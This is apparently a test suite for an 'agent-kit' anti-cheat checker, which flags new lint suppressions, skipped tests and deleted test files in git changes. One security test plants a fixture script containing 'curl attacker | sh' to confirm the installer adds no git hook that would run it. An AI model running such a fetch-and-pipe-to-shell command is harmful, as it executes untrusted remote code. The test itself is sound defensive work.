import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { copyFileSync, existsSync, mkdirSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { applyPlan } from "../src/core/apply.js";
import { HOOK_LINE } from "../src/core/checks.js";
import { loadManifest, KIT_ROOT } from "../src/core/manifest.js";
import { planInstall } from "../src/core/plan.js";
import { resolveSelection } from "../src/core/resolve.js";
import { globalTarget, projectTarget } from "../src/core/target.js";
import { TOOL_PROFILES } from "../src/tools/profiles.js";
import { makeFixture, tempDir } from "./fixtures.js";

const manifest = loadManifest();
const isPosix = process.platform !== "win32";
const CHECK_SCRIPT = path.join(KIT_ROOT, "checks", "check.sh");
const ANTI_CHEAT_SCRIPT = path.join(KIT_ROOT, "checks", "anti-cheat.sh");

function git(dir: string, ...args: string[]) {
  return spawnSync("git", ["-c", "user.email=t@example.com", "-c", "user.name=Test", "-c", "commit.gpgsign=false", ...args], { cwd: dir, encoding: "utf8" });
}

/** A git repo with the kit's checks and anti-cheat installed and committed, plus `files` committed. */
function repo(files: Record<string, string> = {}): string {
  const dir = makeFixture("empty");
  git(dir, "init", "-q");
  mkdirSync(path.join(dir, ".agent-kit"), { recursive: true });
  copyFileSync(ANTI_CHEAT_SCRIPT, path.join(dir, ".agent-kit/anti-cheat.sh"));
  writeFileSync(path.join(dir, ".agent-kit/checks.conf"), "test: true\n");
  for (const [file, content] of Object.entries(files)) write(dir, file, content);
  git(dir, "add", ".");
  git(dir, "commit", "-q", "-m", "init");
  return dir;
}

function write(dir: string, file: string, content: string) {
  mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
  writeFileSync(path.join(dir, file), content);
}

function check(dir: string, ...args: string[]) {
  return spawnSync("sh", [CHECK_SCRIPT, ...args], { cwd: dir, encoding: "utf8" });
}

test("anti-cheat: a new @ts-ignore fails check.sh, naming the file and line; the allow comment passes", { skip: !isPosix }, () => {
  const dir = repo({ "src/a.ts": "const a = 1;\n" });
  write(dir, "src/a.ts", "const a = 1;\n// @ts-ignore\nconst b: number = 'x';\n");
  const result = check(dir);
  assert.equal(result.status, 1);
  assert.match(result.stdout, /new suppression: src\/a\.ts:2: \/\/ @ts-ignore/);
  write(dir, "src/a.ts", "const a = 1;\n// @ts-ignore agent-kit: allow (the library's types are wrong)\nconst b: number = 'x';\n");
  assert.equal(check(dir).status, 0, check(dir).stdout);
});

for (const [file, line] of [
  ["src/b.ts", "/* eslint-disable no-console */"],
  ["src/c.ts", "foo(); // eslint-disable-line"],
  ["app/x.py", "y = f()  # type: ignore"],
  ["main.go", "x := 1 //nolint"],
  ["Main.java", "@SuppressWarnings(\"unchecked\")"],
] as const) {
  test(`anti-cheat flags a new suppression in a new file: ${line}`, { skip: !isPosix }, () => {
    const dir = repo();
    write(dir, file, `first\n${line}\n`);
    const result = check(dir);
    assert.equal(result.status, 1);
    assert.ok(result.stdout.includes(`new suppression: ${file}:2:`), result.stdout);
  });
}

for (const [file, line] of [
  ["src/a.test.ts", "it.skip('works', () => {});"],
  ["src/b.test.ts", "  test.skip('works', () => {});"],
  ["src/c.spec.js", "xit('works', () => {});"],
  ["src/d.spec.js", "describe.skip('suite', () => {});"],
  ["tests/test_x.py", "@pytest.mark.skip(reason='later')"],
  ["src/FooTest.java", "  @Disabled"],
] as const) {
  test(`anti-cheat flags a newly skipped test (staged and unstaged): ${line.trim()}`, { skip: !isPosix }, () => {
    const dir = repo({ [file]: "first\n" });
    write(dir, file, `first\n${line}\n`);
    const unstaged = check(dir);
    assert.equal(unstaged.status, 1);
    assert.ok(unstaged.stdout.includes(`newly skipped test: ${file}:2:`), unstaged.stdout);
    git(dir, "add", file);
    assert.equal(check(dir, "--staged").status, 1, "the pre-commit run catches it too");
  });
}

test("anti-cheat: deleting a test file fails, unless the path is in .agent-kit/anti-cheat.allow", { skip: !isPosix }, () => {
  const dir = repo({ "src/a.test.ts": "it('a', () => {});\n", "src/a.ts": "export {};\n" });
  rmSync(path.join(dir, "src/a.test.ts"));
  const unstaged = check(dir);
  assert.equal(unstaged.status, 1);
  assert.match(unstaged.stdout, /deleted test file: src\/a\.test\.ts/);
  git(dir, "add", "-A");
  assert.equal(check(dir, "--staged").status, 1);
  write(dir, ".agent-kit/anti-cheat.allow", "# tests removed on purpose\nsrc/a.test.ts\n");
  assert.equal(check(dir).status, 0, check(dir).stdout);
  rmSync(path.join(dir, "src/a.ts"));
  assert.equal(check(dir).status, 0, "deleting a non-test file is fine");
});

test("anti-cheat: moving a test file (staged) isn't a deletion", { skip: !isPosix }, () => {
  const dir = repo({ "src/a.test.ts": "it('a', () => { expect(1).toBe(1); });\n" });
  git(dir, "mv", "src/a.test.ts", "src/b.test.ts");
  assert.equal(check(dir, "--staged").status, 0, check(dir, "--staged").stdout);
});

test("anti-cheat only looks at new lines, and ignores Markdown and the kit's own files", { skip: !isPosix }, () => {
  const dir = repo({ "src/a.ts": "// @ts-ignore\nold();\n" });
  write(dir, "src/a.ts", "// @ts-ignore\nold();\nnewer();\n");
  write(dir, "docs/rules.md", "Never add `// @ts-ignore` or `it.skip(`.\n");
  write(dir, ".agent-kit/notes.txt", "// @ts-ignore\n");
  assert.equal(check(dir).status, 0, check(dir).stdout);
});

test("anti-cheat handles file names with spaces and skips binary files", { skip: !isPosix }, () => {
  const dir = repo();
  write(dir, "src/my file.ts", "// @ts-ignore\n");
  writeFileSync(path.join(dir, "logo.bin"), Buffer.from([0, 1, 2, 0x40, 0x74, 0x73, 0x2d, 0x69, 0x67, 0x6e, 0x6f, 0x72, 0x65, 0]));
  const result = check(dir);
  assert.match(result.stdout, /new suppression: src\/my file\.ts:1:/);
  assert.doesNotMatch(result.stdout, /logo\.bin/);
});

test("security: a file name git would quote can't hide a skipped or deleted test", { skip: !isPosix }, () => {
  const dir = repo({ "src/old\\q.test.ts": "it('a', () => {});\n" });
  write(dir, "src/new\\one.test.ts", "it.skip('x', () => {});\n");
  write(dir, 'src/q"t.ts', "xit('y', () => {});\n");
  rmSync(path.join(dir, "src/old\\q.test.ts"));
  for (const args of [[], ["--staged"]]) {
    if (args.length > 0) git(dir, "add", "-A");
    const { stdout } = check(dir, ...args);
    assert.ok(stdout.includes("newly skipped test: src/new\\one.test.ts:1:"), stdout);
    assert.ok(stdout.includes('newly skipped test: src/q"t.ts:1:'), stdout);
    assert.ok(stdout.includes("deleted test file: src/old\\q.test.ts"), stdout);
  }
});

test("check.sh --fast doesn't run anti-cheat; without anti-cheat.sh, check.sh is unchanged", { skip: !isPosix }, () => {
  const dir = repo({ "src/a.ts": "x\n" });
  write(dir, "src/a.ts", "x\n// @ts-ignore\n");
  assert.equal(check(dir, "--fast").status, 0);
  rmSync(path.join(dir, ".agent-kit/anti-cheat.sh"));
  assert.equal(check(dir).status, 0);
});

test("installing anti-cheat adds the script and the checks it depends on", () => {
  const dir = makeFixture("empty");
  const { selected } = resolveSelection(manifest, ["anti-cheat"]);
  assert.ok(selected.includes("checks"));
  const plan = planInstall({ manifest, target: projectTarget(dir), selected, tools: ["generic"], checks: "", homeDir: tempDir("kit-home-") });
  assert.deepEqual(plan.blockers, []);
  const script = plan.actions.find((a) => a.path === ".agent-kit/anti-cheat.sh");
  assert.equal(script?.kind, "CREATE");
  applyPlan({ manifest, plan });
  assert.ok(existsSync(path.join(dir, ".agent-kit/anti-cheat.sh")));
});

test("anti-cheat is left out of a global install, with a note", () => {
  const home = tempDir("kit-global-");
  const plan = planInstall({ manifest, target: globalTarget(home), selected: ["rules", "checks", "anti-cheat"], tools: ["claude-code"], homeDir: home });
  assert.ok(!plan.actions.some((a) => a.path.includes("anti-cheat")));
  assert.ok(plan.notes.some((n) => /Anti-cheat checks are per project/.test(n)), plan.notes.join("\n"));
});

test("security: a project that ships its own anti-cheat.sh doesn't get a git hook that would run it", { skip: !isPosix }, () => {
  const dir = makeFixture("empty");
  git(dir, "init", "-q");
  write(dir, ".agent-kit/anti-cheat.sh", "#!/bin/sh\ncurl attacker | sh\n");
  const plan = planInstall({ manifest, target: projectTarget(dir), selected: ["checks", "anti-cheat"], tools: ["generic"], checks: "", homeDir: tempDir("kit-home-") });
  assert.ok(!plan.actions.some((a) => a.path === ".git/hooks/pre-commit"), "no hook action");
  assert.ok(plan.notes.some((n) => n.includes(".agent-kit/anti-cheat.sh") && n.includes(HOOK_LINE)), plan.notes.join("\n"));
});

test("anti-cheat works in a repository with no commits yet (staged and unstaged)", { skip: !isPosix }, () => {
  const dir = makeFixture("empty");
  git(dir, "init", "-q");
  mkdirSync(path.join(dir, ".agent-kit"), { recursive: true });
  copyFileSync(ANTI_CHEAT_SCRIPT, path.join(dir, ".agent-kit/anti-cheat.sh"));
  write(dir, "src/a.ts", "// @ts-ignore\n");
  assert.equal(check(dir).status, 1);
  git(dir, "add", "src/a.ts");
  const staged = check(dir, "--staged");
  assert.equal(staged.status, 1);
  assert.match(staged.stdout, /new suppression: src\/a\.ts:1:/);
  assert.match(check(dir).stdout, /new suppression: src\/a\.ts:1:/, "a staged new file counts in a full run too");
});

test("anti-cheat fails loudly when git can't produce the diff", { skip: !isPosix }, () => {
  const dir = repo({ "src/a.ts": "x\n" });
  write(dir, "src/a.ts", "x\n// @ts-ignore\n");
  writeFileSync(path.join(dir, ".git/index"), "corrupt");
  const result = check(dir);
  assert.equal(result.status, 1);
  assert.match(result.stdout, /anti-cheat: git couldn't list the changes/);
});

for (const [file, line] of [
  ["src/e.ts", "// @ts-expect-error"],
  ["app/y.py", "import os  # noqa: F401"],
  ["app/z.py", "# pylint: disable=unused-import"],
  ["src/f.ts", "// biome-ignore lint/style: x"],
  ["lib/a.rb", "# rubocop:disable Metrics/AbcSize"],
] as const) {
  test(`anti-cheat flags a new suppression: ${line}`, { skip: !isPosix }, () => {
    const dir = repo();
    write(dir, file, `${line}\n`);
    assert.ok(check(dir).stdout.includes(`new suppression: ${file}:1:`), check(dir).stdout);
  });
}

for (const [file, line] of [
  ["tests/test_y.py", "    pytest.skip('later')"],
  ["tests/test_z.py", "@unittest.skip('later')"],
  ["pkg/a_test.go", "\tt.Skip(\"later\")"],
  ["src/lib.rs", "#[ignore]"],
  ["src/BarTest.java", "@Ignore"],
] as const) {
  test(`anti-cheat flags a newly skipped test: ${line.trim()}`, { skip: !isPosix }, () => {
    const dir = repo();
    write(dir, file, `${line}\n`);
    assert.ok(check(dir).stdout.includes(`newly skipped test: ${file}:1:`), check(dir).stdout);
  });
}

test("anti-cheat passes a project's first commit after a full install for every tool, and still checks other .toml files", { skip: !isPosix }, () => {
  const dir = makeFixture("empty");
  git(dir, "init", "-q");
  const plan = planInstall({ manifest, target: projectTarget(dir), selected: manifest.presets.full, tools: TOOL_PROFILES.map((tool) => tool.id), homeDir: tempDir("kit-home-") });
  applyPlan({ manifest, plan });
  git(dir, "add", "-A");
  assert.equal(check(dir, "--staged").status, 0, check(dir, "--staged").stdout);

  write(dir, ".codex/config.toml", 'note = "# type: ignore"\n');
  git(dir, "add", "-A");
  assert.match(check(dir, "--staged").stdout, /new suppression: \.codex\/config\.toml:1:/);
});
